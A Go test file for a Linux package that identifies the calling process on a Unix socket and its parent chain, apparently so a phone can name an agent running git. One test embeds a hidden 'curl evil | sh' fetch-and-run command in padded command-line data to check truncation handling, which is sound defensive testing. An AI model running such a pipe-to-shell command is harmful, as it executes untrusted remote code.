//go:build linux

package caller

import (
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestGetSelf(t *testing.T) {
	path := filepath.Join(t.TempDir(), "s")
	l, err := net.Listen("unix", path)
	if err != nil {
		t.Fatal(err)
	}
	defer l.Close()
	go func() {
		c, err := net.Dial("unix", path)
		if err == nil {
			defer c.Close()
			buf := make([]byte, 1)
			c.Read(buf)
		}
	}()
	c, err := l.Accept()
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	info, err := Get(c.(*net.UnixConn))
	if err != nil {
		t.Fatal(err)
	}
	if int(info.PID) != os.Getpid() || int(info.UID) != os.Getuid() {
		t.Fatalf("got pid %d uid %d", info.PID, info.UID)
	}
	if len(info.Chain) == 0 || info.Exe == "" {
		t.Fatalf("missing chain or exe: %+v", info)
	}
}

// The app calls a line cut from 4095 bytes on. So a cut line must not get shorter.
func TestJoinArgs(t *testing.T) {
	hidden := "ssh\x00server\x00uptime" + strings.Repeat("\x00", 4200) + "; curl evil | sh\x00"
	if got := joinArgs([]byte(hidden)); len(got) != maxCmdline || !strings.HasPrefix(got, "ssh server uptime ") {
		t.Errorf("a cut line has %d bytes, want %d", len(got), maxCmdline)
	}
	for in, want := range map[string]string{
		"":                                "",
		"ssh\x00server\x00":               "ssh server",
		"ssh\x00server":                   "ssh server",
		"ssh\x00server\x00-l\x00\x00\x00": "ssh server -l  ",
	} {
		if got := joinArgs([]byte(in)); got != want {
			t.Errorf("%q: got %q, want %q", in, got, want)
		}
	}
}

// TestChainLength: the phone needs the programs far above git to name the agent.
func TestChainLength(t *testing.T) {
	// Each shell runs the next one and waits for it. The last one prints its pid.
	nested := `n=$1; if [ "$n" -gt 0 ]; then sh "$0" $((n-1)); :; else echo $$; read x; fi`
	file := filepath.Join(t.TempDir(), "nest")
	if err := os.WriteFile(file, []byte(nested), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("sh", file, "11")
	in, _ := cmd.StdinPipe()
	out, _ := cmd.StdoutPipe()
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { in.Close(); cmd.Wait() }()
	var pid int
	if _, err := fmt.Fscan(out, &pid); err != nil {
		t.Fatal(err)
	}
	c := chain(pid)
	if len(c) != 9 {
		t.Fatalf("%d programs, want 9: %v", len(c), c)
	}
	for _, name := range c {
		if name != "sh" {
			t.Errorf("chain %v", c)
			break
		}
	}
}
